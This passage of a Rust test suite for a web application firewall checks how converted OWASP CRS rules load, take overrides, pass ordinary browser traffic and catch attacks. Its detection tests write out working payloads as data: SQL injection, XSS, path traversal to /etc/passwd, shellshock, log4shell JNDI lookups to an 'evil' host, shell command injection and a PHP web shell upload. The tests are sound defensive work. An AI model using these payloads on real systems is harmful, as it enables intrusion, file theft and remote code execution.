            &crs_data_dir(),
        );
        assert_eq!(checker.rule_count(), 1);
        // "/bin/bash" percent-encoded.
        let ctx = make_ctx_with_query("cmd=%2Fbin%2Fbash");
        assert!(checker.check(&ctx).is_some(), "CRS @pmFromFile runs after urlDecodeUni");
    }

    #[test]
    fn pm_from_file_missing_wordlist_is_rejected() {
        let checker = OWASPCheck::from_yaml_with_data_dir(
            &single_rule_yaml("query", "pm_from_file", "no-such-list.data"),
            &crs_data_dir(),
        );
        let summary = checker.load_summary();
        assert_eq!(checker.rule_count(), 0);
        assert_eq!(summary.count(RejectCategory::DataFile), 1);
        assert_eq!(summary.rule_ids(RejectCategory::DataFile), vec!["TEST-RULE"]);
    }

    #[test]
    fn pm_from_file_rejects_path_traversal() {
        for name in ["'../secrets.data'", "'/etc/passwd'"] {
            let checker =
                OWASPCheck::from_yaml_with_data_dir(&single_rule_yaml("query", "pm_from_file", name), &crs_data_dir());
            assert_eq!(checker.rule_count(), 0, "{name} must not escape the data dir");
            assert_eq!(checker.load_summary().count(RejectCategory::DataFile), 1);
        }
    }

    #[test]
    fn pm_from_file_without_data_dir_is_rejected_not_skipped() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("query", "pm_from_file", "unix-shell.data"));
        assert_eq!(checker.rule_count(), 0);
        assert_eq!(checker.load_summary().count(RejectCategory::DataFile), 1);
    }

    #[test]
    fn wordlist_parsing_skips_comments_and_blanks() {
        let dir = std::env::temp_dir().join(format!("prx-waf-owasp-wordlist-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("list.data");
        std::fs::write(&path, "# a comment\n\n  spaced-entry  \nplain\n").unwrap();

        let checker =
            OWASPCheck::from_yaml_with_data_dir(&single_rule_yaml("query", "pm_from_file", "list.data"), &dir);
        assert_eq!(checker.rule_count(), 1);
        assert!(checker.check(&make_ctx_with_query("x=spaced-entry")).is_some());
        assert!(checker.check(&make_ctx_with_query("x=plain")).is_some());
        assert!(
            checker.check(&make_ctx_with_query("x=a comment")).is_none(),
            "comment lines must not become patterns"
        );

        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn empty_wordlist_is_rejected() {
        let dir = std::env::temp_dir().join(format!("prx-waf-owasp-empty-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("empty.data"), "# only comments\n\n").unwrap();

        let checker =
            OWASPCheck::from_yaml_with_data_dir(&single_rule_yaml("query", "pm_from_file", "empty.data"), &dir);
        assert_eq!(checker.rule_count(), 0);
        assert_eq!(checker.load_summary().count(RejectCategory::DataFile), 1);

        std::fs::remove_dir_all(&dir).ok();
    }

    // ── Shipped rule-set inventory ───────────────────────────────────────────

    /// Reconciliation baseline for the shipped CRS conversion.
    ///
    /// These numbers are the accounting basis for external conformance runs.
    /// If `rules/owasp-crs/` is re-synced from upstream this test is expected
    /// to fail — update it deliberately and re-publish the coverage figures.
    #[test]
    fn shipped_crs_inventory_is_fully_accounted_for() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let summary = checker.load_summary();

        assert!(summary.source_errors.is_empty(), "shipped rule set must parse cleanly");
        // 286 before the multipart parser: CRS-920120 and CRS-920121 are
        // declared now that `FILES` / `FILES_NAMES` exist to carry them. 288
        // before `header:<name>`: six 920 rules that read one request header by
        // name are declared now that there is a field for them — 920210,
        // 920275, 920310, 920520, 920521, 920600. 294 before the request
        // content-type policy (B59): 920420, 920480 and 920530, written by hand
        // because the converter cannot express their `@within` list.
        assert_eq!(
            summary.compiled, summary.attempted,
            "all declared CRS rules must compile"
        );
        assert_eq!(checker.rule_count(), summary.compiled);
        assert_eq!(
            summary.rejected.len(),
            0,
            "no declared CRS rule may remain rejected: {:?}",
            summary.rejected
        );

        assert_eq!(
            checker.request_rule_count() + checker.response_rule_count(),
            checker.rule_count()
        );
        assert!(checker.request_rule_count() >= 238, "request-phase rules");
        assert!(checker.response_rule_count() >= 59, "response-phase rules");

        // Nothing is enforced in a form the upstream rule would not recognise.
        // Every rejection names the `ModSecurity` construct this engine cannot
        // evaluate, so the startup WARN doubles as the "not supported yet"
        // inventory.  Re-syncing CRS is expected to move these numbers.
        let by_field = |name: &str| {
            summary
                .rejected
                .iter()
                .filter(|r| matches!(&r.reason, RejectReason::UnsupportedField(f) if f == name))
                .count()
        };
        // The CRS 95x block is response-phase in its entirety and is now
        // evaluated rather than rejected, so nothing is left in this bucket.
        assert_eq!(by_field("response_body"), 0, "RESPONSE_BODY is evaluated");
        assert_eq!(by_field("response_status"), 0, "RESPONSE_STATUS is evaluated");
        // `FILES` / `FILES_NAMES` and `MULTIPART_PART_HEADERS` used to be the
        // two largest sentinels here (5 rules and 2 rules). Both are now real
        // surfaces fed by the `multipart/form-data` parser, so nothing is left
        // in either bucket. `REQUEST_HEADERS:X-Filename` and friends used to be
        // dropped from those same rules — narrowing them rather than losing
        // them — and are now read by name through `Field::Named`.
        assert_eq!(by_field("unmapped_files"), 0, "FILES is parsed");
        assert_eq!(by_field("unmapped_files_names"), 0, "FILES_NAMES is parsed");
        assert_eq!(
            by_field("unmapped_multipart_part_headers"),
            0,
            "MULTIPART_PART_HEADERS is parsed"
        );
        assert_eq!(
            by_field("unmapped_count_request_headers_range"),
            0,
            "CRS-921230 compiled"
        );
        assert_eq!(by_field("unmapped_chained_tx_variable"), 0, "CRS-931130 compiled");
        assert_eq!(by_field("unmapped_chained_args_self_equality"), 0, "CRS-942130");
        assert_eq!(summary.rejected_field_count(), 0, "all CRS fields compile");
        assert!(
            summary
                .rejected
                .iter()
                .filter(|r| r.reason.category() == RejectCategory::UnsupportedField)
                .all(|r| matches!(&r.reason, RejectReason::UnsupportedField(f)
                    if f.starts_with("unmapped_"))),
            "an unsupported field must be an unmapped-variable marker"
        );
        assert_eq!(
            summary.rejected_operator_count(),
            0,
            "all CRS operators are implemented"
        );
        // Every `t:` the shipped conversion declares is implemented.  CRS
        // v4.25.0's request-phase files use 17 distinct transformations —
        // `urlDecodeUni`, `jsDecode`, `lowercase`, `htmlEntityDecode`,
        // `utf8toUnicode`, `removeNulls`, `cssDecode`, `cmdLine`,
        // `removeWhitespace`, `replaceComments`, `normalizePath`,
        // `escapeSeqDecode`, `compressWhitespace`, `normalizePathWin`,
        // `base64Decode`, `length`, `removeCommentsChar` — and a rule naming
        // one this engine lacks is dropped, not approximated.
        assert_eq!(
            summary.count(RejectCategory::UnsupportedTransformation),
            0,
            "every declared transformation must be implemented"
        );
        // CRS-921250 now compiles (`equals` on individual `cookies` values).
        assert_eq!(summary.count(RejectCategory::FieldOperatorMismatch), 0);
        assert_eq!(summary.count(RejectCategory::InvalidValue), 0);
        assert_eq!(summary.count(RejectCategory::DataFile), 0, "every wordlist must load");
        // A chained rule the converter could not express is refused by its
        // `field`, before the chain is even looked at; this category only fires
        // for a hand-written rule file.
        assert_eq!(summary.count(RejectCategory::Chain), 0);

        // Every `ModSecurity` `chain` in the shipped set is enforced with all
        // of its conditions, or not at all.  Enforcing only the first condition
        // is what made CRS-944110 block any request mentioning "runtime".
        let chained: Vec<&str> = checker
            .rules
            .iter()
            .filter(|r| !r.chain.is_empty())
            .map(|r| r.id.as_str())
            .collect();
        assert_eq!(
            chained,
            [
                "CRS-944110",
                "CRS-944120",
                "CRS-933150",
                // The content-type policy (B59): a capture, then the list.
                "CRS-920420",
                "CRS-920480",
                "CRS-920200",
                // Joins the set with the by-name header accessor: its head is
                // `REQUEST_HEADERS:Accept "@rx ^$"`, and both links (`!^OPTIONS$`
                // on the method, `!@pm` on the User-Agent) were already
                // expressible.
                "CRS-920310",
                // Joins the set with the `multipart/form-data` parser: its head
                // is `FILES @pmFromFile restricted-upload.data`, which had no
                // field to read before.
                "CRS-932180",
                "CRS-932200",
                "CRS-932205",
                "CRS-932206",
                "CRS-932207",
                "CRS-932240",
                "CRS-943110",
                "CRS-943120",
                "CRS-942130",
                "CRS-942131",
                "CRS-942440",
                "CRS-942521",
                "CRS-941310",
            ],
            "chained rules enforced in full"
        );

        // `all` walks every request header value, so it is reserved for the
        // rules whose upstream variable list really is the whole request.  The
        // rest name the surfaces they read.  If a re-sync pushes this back up,
        // the converter's surface mapping has regressed.
        let catch_all = checker
            .rules
            .iter()
            .filter(|r| r.head.field == CondField::Request(Field::Multi(Surfaces::ALL)))
            .count();
        // Was 6 before `REQUEST_URI_RAW` / `REQUEST_LINE` got their own field
        // (CRS-944130 / CRS-944150 / CRS-944151 name `REQUEST_LINE`, which used
        // to fold into `path`), then 3, and now none at all: `all` is the union
        // of *whole* surfaces, and a variable list reaching `ARGS` no longer
        // contributes the whole query string to it.  Those three rules now name
        // `path+args+args_names+body+cookies+cookies_names+headers`, which is
        // strictly more precise — the entire request minus the cross-parameter
        // matching.
        assert_eq!(catch_all, 0, "rules scanning the entire request");

        // No response-phase rule may end up in the *request* pipeline: its
        // patterns describe server output, and matching them against a request
        // is a pure false positive. They live in `response_rules` instead.
        let leaked: Vec<&str> = checker
            .rules
            .iter()
            .filter(|r| r.reads_response())
            .map(|r| r.id.as_str())
            .collect();
        assert!(
            leaked.is_empty(),
            "response-phase rules must not be in the request pipeline: {leaked:?}"
        );
    }

    /// A request built from parts, for probing the shipped rule set the way a
    /// real client would exercise it.
    fn probe(method: &str, path: &str, query: &str, headers: &[(&str, &str)], body: &str, paranoia: u8) -> RequestCtx {
        let mut ctx = make_ctx(method, path, body.len() as u64);
        ctx.query = query.into();
        ctx.body_preview = Bytes::copy_from_slice(body.as_bytes());
        for (name, value) in headers {
            ctx.headers.insert((*name).into(), (*value).into());
        }
        let dc = DefenseConfig {
            owasp_set: true,
            owasp_paranoia: paranoia,
            ..DefenseConfig::default()
        };
        ctx.host_config = Arc::new(HostConfig {
            code: "test".into(),
            host: "example.com".into(),
            defense_config: dc,
            ..HostConfig::default()
        });
        ctx
    }

    /// A one-rule set that matches every request, with the action left open so
    /// a test can compile the same rule as `log` and as `block`.
    const PROBE_RULE: &str = r#"
version: "1.0"
rules:
  - id: PROBE-001
    name: Matches every request path
    category: probe
    severity: critical
    paranoia: 1
    field: path
    operator: contains
    value: "/"
    action: ACTION
"#;

    /// A check with a live audit log attached, plus the drain side, so a test
    /// can read exactly what the check recorded.
    fn audited(yaml: &str) -> (OWASPCheck, crate::audit_log::AuditLogWorker) {
        let sink = Arc::new(AuditLogSink::new(&waf_common::AuditLogConfig {
            enabled: true,
            ..waf_common::AuditLogConfig::default()
        }));
        let worker = sink.take_worker().expect("worker taken once");
        let check = OWASPCheck::from_yaml(yaml)
            .with_config(&OwaspConfig::default())
            .with_audit_log(Some(sink));
        (check, worker)
    }

    /// One override row, already resolved.
    fn override_spec(rule_id: &str, host_code: Option<&str>, state: RuleState) -> RuleOverrideSpec {
        RuleOverrideSpec {
            rule_id: rule_id.to_owned(),
            host_code: host_code.map(str::to_owned),
            state,
        }
    }

    /// `probe`, but for a named host, so per-host override scoping can be tested.
    fn probe_for_host(host_code: &str) -> RequestCtx {
        let mut ctx = probe("GET", "/anything", "", &[], "", 1);
        let mut cfg = HostConfig::clone(&ctx.host_config);
        cfg.code = host_code.to_owned();
        ctx.host_config = Arc::new(cfg);
        ctx
    }

    // ── Operator overrides ────────────────────────────────────────────────────

    #[test]
    fn disabling_a_rule_stops_it_blocking_and_restoring_it_brings_it_back() {
        let checker =
            OWASPCheck::from_yaml(&PROBE_RULE.replace("ACTION", "block")).with_config(&OwaspConfig::default());
        let ctx = probe("GET", "/anything", "", &[], "", 1);
        assert!(checker.check(&ctx).is_some(), "the rule blocks before any override");

        let report = checker.load_overrides(&[override_spec("PROBE-001", None, RuleState::Disabled)]);
        assert_eq!(report.applied, 1);
        assert_eq!(report.disabled, 1);
        assert_eq!(report.unknown_rule_ids, [] as [String; 0]);
        assert!(
            checker.check(&ctx).is_none(),
            "a disabled rule must not be evaluated, let alone block"
        );

        // Removing the row restores the declared behaviour with no reload of
        // the rule set itself.
        checker.load_overrides(&[]);
        assert!(checker.check(&ctx).is_some(), "clearing the override restores the rule");
        assert_eq!(checker.override_counts(), (0, 0));
    }

    #[test]
    fn a_log_only_override_records_the_match_and_stops_it_scoring() {
        let (checker, mut worker) = audited(&PROBE_RULE.replace("ACTION", "block"));
        let ctx = probe("GET", "/anything", "", &[], "", 1);
        assert!(checker.check(&ctx).is_some());
        let blocked = worker.drain_to_string();
        assert!(blocked.contains("[id \"949110\"]"), "baseline is a block: {blocked}");

        checker.load_overrides(&[override_spec("PROBE-001", None, RuleState::LogOnly)]);
        assert_eq!(checker.override_counts(), (0, 1));
        assert!(
            checker.check(&ctx).is_none(),
            "a log-only rule contributes no score, so the threshold is never reached"
        );
        let recorded = worker.drain_to_string();
        assert!(
            recorded.contains("[ref \"PROBE-001\"]") && recorded.contains("[score \"0\"]"),
            "the downgraded rule must still be recorded — otherwise 'observe first' observes \
             nothing: {recorded}"
        );
        assert!(
            !recorded.contains("[id \"949110\"]"),
            "nothing was blocked, so no blocking-evaluation line: {recorded}"
        );
    }

    #[test]
    fn a_disabled_rule_is_not_even_recorded() {
        let (checker, mut worker) = audited(&PROBE_RULE.replace("ACTION", "block"));
        checker.load_overrides(&[override_spec("PROBE-001", None, RuleState::Disabled)]);
        assert!(checker.check(&probe("GET", "/anything", "", &[], "", 1)).is_none());
        assert!(
            worker.drain_to_string().is_empty(),
            "`disabled` means the rule is not evaluated at all — that is what makes it a hole and \
             `log_only` the tuning tool"
        );
    }

    #[test]
    fn a_host_scoped_override_layers_on_top_of_the_global_one() {
        let checker =
            OWASPCheck::from_yaml(&PROBE_RULE.replace("ACTION", "block")).with_config(&OwaspConfig::default());
        checker.load_overrides(&[
            override_spec("PROBE-001", None, RuleState::Disabled),
            override_spec("PROBE-001", Some("noisy-app"), RuleState::Active),
        ]);
        assert!(
            checker.check(&probe_for_host("some-other-host")).is_none(),
            "the global row governs every host without rows of its own"
        );
        assert!(
            checker.check(&probe_for_host("noisy-app")).is_some(),
            "a host row must be able to cancel the global one, or per-host scoping is decorative"
        );
    }

    #[test]
    fn a_host_scoped_disable_leaves_every_other_host_enforcing() {
        let checker =
            OWASPCheck::from_yaml(&PROBE_RULE.replace("ACTION", "block")).with_config(&OwaspConfig::default());
        let report = checker.load_overrides(&[override_spec("PROBE-001", Some("noisy-app"), RuleState::Disabled)]);
        assert_eq!(report.hosts, 1);
        assert_eq!(
            checker.override_counts(),
            (0, 0),
            "the global layer is untouched by a host-scoped row"
        );
        assert!(checker.check(&probe_for_host("noisy-app")).is_none());
        assert!(checker.check(&probe_for_host("everyone-else")).is_some());
    }

    #[test]
    fn both_spellings_of_a_rule_id_resolve() {
        const RULE: &str = r#"
version: "1.0"
rules:
  - id: CRS-942100
    name: Probe
    crs_id: 942100
    category: sqli
    severity: critical
    paranoia: 1
    field: path
    operator: contains
    value: "/"
    action: block
"#;
        let checker = OWASPCheck::from_yaml(RULE).with_config(&OwaspConfig::default());
        assert!(checker.knows_rule("CRS-942100"));
        assert!(checker.knows_rule("942100"), "the bare upstream number must resolve");
        assert!(!checker.knows_rule("942101"));

        let ctx = probe("GET", "/anything", "", &[], "", 1);
        checker.load_overrides(&[override_spec("942100", None, RuleState::Disabled)]);
        assert!(
            checker.check(&ctx).is_none(),
            "disabling by the upstream number must take effect, not silently miss"
        );
    }

    #[test]
    fn an_override_for_an_unknown_rule_is_reported_not_swallowed() {
        let checker =
            OWASPCheck::from_yaml(&PROBE_RULE.replace("ACTION", "block")).with_config(&OwaspConfig::default());
        let report = checker.load_overrides(&[
            override_spec("PROBE-001", None, RuleState::Disabled),
            override_spec("CRS-000000", None, RuleState::Disabled),
        ]);
        assert_eq!(report.applied, 1);
        assert_eq!(report.unknown_rule_ids, vec!["CRS-000000".to_owned()]);
    }

    #[test]
    fn a_response_rule_can_be_disabled_independently_of_the_request_ones() {
        const RULES: &str = r#"
version: "1.0"
rules:
  - id: REQ-001
    name: Request probe
    category: probe
    severity: critical
    paranoia: 1
    field: path
    operator: contains
    value: "/"
    action: block
  - id: RESP-001
    name: Response probe
    category: probe
    severity: critical
    paranoia: 1
    field: response_body
    operator: contains
    value: "secret"
    action: block
"#;
        let checker = OWASPCheck::from_yaml(RULES).with_config(&OwaspConfig::default());
        assert_eq!(checker.request_rule_count(), 1);
        assert_eq!(checker.response_rule_count(), 1);

        checker.load_overrides(&[override_spec("RESP-001", None, RuleState::Disabled)]);
        let registry = checker.registry(None);
        let by_id = |id: &str| {
            registry
                .iter()
                .find(|r| r.id == id)
                .map(|r| r.state)
                .expect("rule is listed")
        };
        assert_eq!(by_id("REQ-001"), RuleState::Active, "the request rule is untouched");
        assert_eq!(by_id("RESP-001"), RuleState::Disabled);
        assert!(
            checker.check(&probe("GET", "/anything", "", &[], "", 1)).is_some(),
            "disabling a response rule must not disturb the request phase"
        );
    }

    #[test]
    fn the_registry_describes_every_enforced_rule() {
        let checker = OWASPCheck::from_directory(&crs_dir()).with_config(&OwaspConfig::default());
        let registry = checker.registry(None);
        assert_eq!(
            registry.len(),
            checker.rule_count(),
            "the registry is the enforced set, no more and no less"
        );
        let sqli = registry
            .iter()
            .find(|r| r.id == "CRS-942100")
            .expect("the shipped set contains CRS-942100");
        assert_eq!(sqli.crs_id, Some(942_100));
        assert_eq!(sqli.category, "sqli");
        assert_eq!(sqli.declared_action, "score");
        assert_eq!(sqli.severity, "critical");
        assert_eq!(sqli.state, RuleState::Active);
        assert_eq!(sqli.phase, "request");
        assert!(
            sqli.source.ends_with("sqli.yaml"),
            "the registry names the file a rule came from: {}",
            sqli.source
        );
        assert!(
            registry.iter().all(|r| !r.id.is_empty() && !r.name.is_empty()),
            "every listed rule is identifiable"
        );
    }

    #[test]
    fn an_override_row_is_resolved_the_same_way_wherever_it_is_read() {
        assert_eq!(RuleState::from_row(Some(false), None), Ok(RuleState::Disabled));
        assert_eq!(RuleState::from_row(Some(true), None), Ok(RuleState::Active));
        assert_eq!(RuleState::from_row(None, Some("log")), Ok(RuleState::LogOnly));
        assert_eq!(RuleState::from_row(Some(true), Some("log")), Ok(RuleState::LogOnly));
        assert_eq!(RuleState::from_row(None, Some("block")), Ok(RuleState::Active));
        assert_eq!(RuleState::from_row(None, Some("SCORE")), Ok(RuleState::Active));
        assert_eq!(
            RuleState::from_row(None, None),
            Err(RuleOverrideError::Empty),
            "a row that changes nothing is a mistake, not a no-op to be stored"
        );
        assert_eq!(
            RuleState::from_row(Some(false), Some("log")),
            Err(RuleOverrideError::Contradictory)
        );
        assert_eq!(
            RuleState::from_row(None, Some("deny")),
            Err(RuleOverrideError::UnsupportedAction("deny".to_owned())),
            "escalating a rule to an unconditional deny is not implemented and must not be stored"
        );
    }

    #[test]
    fn overrides_do_not_change_the_shipped_verdicts_when_none_are_configured() {
        // The guarantee the go-ftw ratchet depends on: the override layer is
        // inert until an operator uses it.
        let checker = OWASPCheck::from_directory(&crs_dir()).with_config(&OwaspConfig::default());
        let sqli = probe("GET", "/", "id=1'+or+'1'='1", &[], "", 1);
        let before = checker.check(&sqli).map(|d| d.rule_id);
        checker.load_overrides(&[]);
        assert_eq!(checker.check(&sqli).map(|d| d.rule_id), before);
        assert_eq!(checker.override_counts(), (0, 0));
    }

    /// The headers an ordinary browser sends.
    fn browser_headers() -> Vec<(&'static str, &'static str)> {
        vec![
            (
                "user-agent",
                "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36",
            ),
            (
                "accept",
                "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            ),
            ("accept-encoding", "gzip, deflate, br, zstd"),
            ("accept-language", "en-GB,en;q=0.9"),
            ("referer", "https://shop.example.com/products?page=2&sort=price"),
            ("cookie", "session=8f3ab21c9de4; locale=en_GB; cart_items=3"),
        ]
    }

    const MULTIPART_UPLOAD: &str = "------WebKitFormBoundaryABC\r\n\
Content-Disposition: form-data; name=\"file\"; filename=\"quarterly-report.pdf\"\r\n\
Content-Type: application/pdf\r\n\r\n\
%PDF-1.4 quarterly figures\r\n\
------WebKitFormBoundaryABC--\r\n";

    /// Ordinary traffic that the shipped CRS conversion used to block.
    ///
    /// Every entry here was verified to be blocked before the variable mapping
    /// was corrected, and the rule that blocked it is named.  The common cause
    /// was a `ModSecurity` variable the converter did not recognise, or a
    /// narrow one it widened: the rule then ran against request surfaces its
    /// pattern was never written for.
    #[test]
    fn crs_conversion_does_not_block_ordinary_traffic() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let browser = browser_headers();
        let form = [
            ("content-type", "application/x-www-form-urlencoded"),
            ("cookie", "session=8f3ab21c9de4"),
        ];

        let cases: Vec<(&str, RequestCtx)> = vec![
            // CRS-933150 matches the PHP function name `urlencode`, and
            // `application/x-www-form-urlencoded` contains it: with the rule on
            // a field that walks header values, every HTML form POST was
            // blocked at the default paranoia level.
            (
                "urlencoded form POST",
                probe(
                    "POST",
                    "/account/settings",
                    "",
                    &form,
                    "display_name=Jo+Smith&api_key=k_live_9f2&timezone=Europe%2FLondon",
                    1,
                ),
            ),
            // CRS-941130 matches `xhtml`, which every browser sends in `Accept`.
            (
                "plain browser page view",
                probe("GET", "/products/laptop-pro-14", "page=2&sort=price", &browser, "", 1),
            ),
            // CRS-933110 / CRS-944140 test *uploaded file names* for a script
            // extension.  Run over the whole request they matched the URL path.
            (
                "GET a .php URL",
                probe("GET", "/wp-admin/admin-ajax.php", "action=heartbeat", &browser, "", 1),
            ),
            (
                "GET a .phtml URL",
                probe("GET", "/app/legacy.phtml", "", &browser, "", 1),
            ),
            (
                "GET a .jsp URL",
                probe("GET", "/portal/dashboard.jsp", "tab=1", &browser, "", 1),
            ),
            (
                "Referer pointing at a .php page",
                probe("GET", "/", "", &[("referer", "https://shop.example/cart.php")], "", 1),
            ),
            // CRS-922130 reads `MULTIPART_PART_HEADERS`; over the whole request
            // its pattern reduces to "whitespace, a word, a colon".
            (
                "shebang + YAML request body",
                probe("POST", "/api/save", "", &[], "#!/opt/app/runner\nname: demo", 1),
            ),
            (
                "Ruby error text in a log payload",
                probe(
                    "POST",
                    "/api/log",
                    "",
                    &[],
                    "log=undefined method `foo' for nil:NilClass",
                    1,
                ),
            ),
            (
                "legitimate multipart file upload",
                probe(
                    "POST",
                    "/upload",
                    "",
                    &[(
                        "content-type",
                        "multipart/form-data; boundary=----WebKitFormBoundaryABC",
                    )],
                    MULTIPART_UPLOAD,
                    1,
                ),
            ),
            // CRS-932180 tests uploaded file names against restricted-upload.data,
            // which lists `.env`; the raw body is not a file name.
            (
                "documentation mentioning .env keys",
                probe(
                    "POST",
                    "/api/docs",
                    "",
                    &[("content-type", "text/plain")],
                    "Set APP_KEY= and DB_PASSWORD= in your .env before booting",
                    1,
                ),
            ),
            (
                "JSON API request",
                probe(
                    "POST",
                    "/api/v2/orders",
                    "",
                    &[
                        ("content-type", "application/json"),
                        ("authorization", "Bearer eyJhbGciOiJIUzI1NiJ9.e30.sig"),
                    ],
                    "{\"items\":[{\"sku\":\"AB-12\",\"qty\":2}],\"note\":\"leave at door\"}",
                    1,
                ),
            ),
            // CRS-921230 detects `Range` headers at paranoia 3; ordinary
            // byte-range media requests remain allowed at paranoia 2.
            (
                "byte-range media request",
                probe("GET", "/media/clip.mp4", "", &[("range", "bytes=1024-2047")], "", 2),
            ),
            // CRS-942130 without its chained `TX:1 @streq %{TX.2}` reduces to
            // "block any `word = word`".
            (
                "template placeholder in a body",
                probe("POST", "/api/render", "", &[], "tpl=hello #{name}", 2),
            ),
            (
                "ordinary key/value query string",
                probe("GET", "/search", "sort=price&view=grid", &[], "", 2),
            ),
        ];

        for (label, ctx) in &cases {
            assert!(
                checker.check(ctx).is_none(),
                "{label} must not be blocked, got {:?}",
                checker.check(ctx).and_then(|d| d.rule_id)
            );
        }
    }

    /// The narrowed fields must not cost detection: each payload is placed on a
    /// surface the upstream CRS rule genuinely reads.
    ///
    /// Every body probe therefore declares the `Content-Type` its payload is
    /// actually shaped like. That is not a formality: upstream picks the body
    /// processor — and with it which variables the body populates at all —
    /// from that header alone ([`body_processors`]), so a `name=value` body
    /// sent without it reaches neither `ARGS_POST` upstream nor here.
    #[test]
    fn crs_conversion_still_detects_attacks_on_every_surface() {
        let checker = OWASPCheck::from_directory(&crs_dir());

        let cases: Vec<(&str, RequestCtx)> = vec![
            (
                "sqli in query string",
                probe("GET", "/list", "id=1' OR '1'='1", &[], "", 1),
            ),
            (
                "sqli in urlencoded POST body",
                probe(
                    "POST",
                    "/login",
                    "",
                    &[("content-type", "application/x-www-form-urlencoded")],
                    "user=admin%27+OR+1%3D1--+&pw=x",
                    1,
                ),
            ),
            (
                "sqli union in a JSON body",
                probe(
                    "POST",
                    "/api/q",
                    "",
                    &[("content-type", "application/json")],
                    "{\"q\":\"1 UNION SELECT password FROM users\"}",
                    1,
                ),
            ),
            (
                "xss in query string",
                probe("GET", "/s", "q=<script>alert(1)</script>", &[], "", 1),
            ),
            (
                "xss in a POST body",
                probe(
                    "POST",
                    "/comment",
                    "",
                    &[("content-type", "application/x-www-form-urlencoded")],
                    "text=%3Cscript%3Ealert%281%29%3C%2Fscript%3E",
                    1,
                ),
            ),
            (
                "xss in a cookie value",
                probe("GET", "/", "", &[("cookie", "theme=<script>alert(1)</script>")], "", 1),
            ),
            (
                "path traversal in query",
                probe("GET", "/download", "f=../../../../etc/passwd", &[], "", 1),
            ),
            (
                "path traversal in body",
                probe(
                    "POST",
                    "/render",
                    "",
                    &[("content-type", "application/x-www-form-urlencoded")],
                    "tpl=../../../../etc/passwd",
                    1,
                ),
            ),
            (
                "shellshock in User-Agent",
                probe(
                    "GET",
                    "/cgi-bin/x",
                    "",
                    &[("user-agent", "() { :;}; /bin/bash -c 'id'")],
                    "",
                    1,
                ),
            ),
            (
                "log4shell in a header",
                probe("GET", "/", "", &[("x-api-version", "${jndi:ldap://evil/a}")], "", 1),
            ),
            (
                "log4shell in a cookie",
                probe("GET", "/", "", &[("cookie", "sid=${jndi:ldap://evil/a}")], "", 1),
            ),
            (
                "rce in a POST body",
                probe(
                    "POST",
                    "/run",
                    "",
                    &[("content-type", "application/x-www-form-urlencoded")],
                    "cmd=;/bin/cat /etc/passwd",
                    1,
                ),
            ),
            (
                "php web shell uploaded through multipart",
                probe(
                    "POST",
                    "/upload",
                    "",
                    &[(
                        "content-type",
                        "multipart/form-data; boundary=----WebKitFormBoundaryABC",
                    )],
                    "------WebKitFormBoundaryABC\r\n\
Content-Disposition: form-data; name=\"file\"; filename=\"shell.php\"\r\n\r\n\
<?php system($_GET['c']); ?>\r\n\
------WebKitFormBoundaryABC--\r\n",
                    1,
                ),
            ),
            (
                "scanner user-agent",
                probe("GET", "/", "", &[("user-agent", "Nikto/2.1.6")], "", 1),
            ),
            (
                "unix shell payload in Referer",
                probe("GET", "/", "", &[("referer", "http://x/?a=;cat /etc/passwd")], "", 2),
            ),
            (
                "os file name in Referer",
                probe("GET", "/", "", &[("referer", "/etc/shadow")], "", 2),
            ),
        ];

        for (label, ctx) in &cases {
            let hit = checker.check(ctx);
            assert!(hit.is_some(), "{label} must still be detected");
        }
    }

    /// The `rules/` tree holds seven rule directories and the engine loads
    /// exactly one of them ([`DEFAULT_RULES_DIR`]).  The other six are not
    /// dead weight by accident — they were audited rule by rule and left off
    /// for cause (`rules/README.md`, "Audit: why the other directories are
    /// off").
    ///
    /// This pins what each directory *would* contribute if someone pointed the
    /// loader at it, so the audit's arithmetic stays checkable and so a rule
    /// added to one of them cannot arrive unnoticed.  `declared` is what the
    /// YAML says; `compiled` is what survives
    /// [`Loader::compile`].  Where they differ, the gap is a rule this engine
    /// cannot evaluate — usually a PCRE-only regex, which `regex` rejects.
    #[test]
    fn rule_directory_load_status_is_pinned() {
        // (directory, declared, compiled)
        let expected = [
            ("owasp-crs", 297, 297),
            ("advanced", 77, 75),
            ("owasp-api", 64, 61),
            ("modsecurity", 46, 40),
            ("cve-patches", 39, 39),
            ("bot-detection", 42, 42),
            ("custom", 7, 7),
        ];

        let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules");
        for (name, declared, compiled) in expected {
            let checker = OWASPCheck::from_directory(&root.join(name));
            let summary = checker.load_summary();
            assert!(
                summary.source_errors.is_empty(),
                "rules/{name}/: unreadable source(s): {:?}",
                summary.source_errors
            );
            assert_eq!(summary.attempted, declared, "rules/{name}/: declared rule count");
            assert_eq!(summary.compiled, compiled, "rules/{name}/: compiled rule count");
        }

        // `rules/geoip/` held two rules naming `geo_iso` / `geo_isp`, which are
        // not fields this engine has (`Field::parse`), against an operator it
        // does not implement (`in`), for a phase that cannot reach `ctx.geo` at
        // all.  Zero of them could ever compile, so the file was removed rather
        // than left looking like configuration; country blocking goes through
        // the custom-rules engine.  Assert the directory holds no rule file, so
        // a future one has to justify itself.
        let geoip = root.join("geoip");
        assert!(geoip.is_dir(), "rules/geoip/ keeps its README");
        let yaml_files: Vec<_> = std::fs::read_dir(&geoip)
            .expect("read rules/geoip/")
            .flatten()
            .map(|e| e.path())
            .filter(|p| p.extension().and_then(OsStr::to_str) == Some("yaml"))
            .collect();
        assert!(
            yaml_files.is_empty(),
            "rules/geoip/ cannot hold enforceable rules — the OWASP phase has no geographic field: {yaml_files:?}"
        );
    }

    /// The single measurement that decides `rules/advanced/`.
    ///
    /// `ADV-SSRF-001`..`004` are `field: all`, `severity: critical`,
    /// `paranoia: 1`, `action: block` — and `all` covers every request *header
    /// value* ([`Surfaces::ALL`]).  A private address anywhere in
    /// `X-Forwarded-For` therefore reaches the inbound threshold on its own.
    /// That header is not an attack signal; it is what every load balancer and
    /// every ingress controller in front of this proxy appends, which makes
    /// enabling the directory a site-wide outage rather than a tuning problem.
    ///
    /// Kept as a test rather than a paragraph because the paragraph in
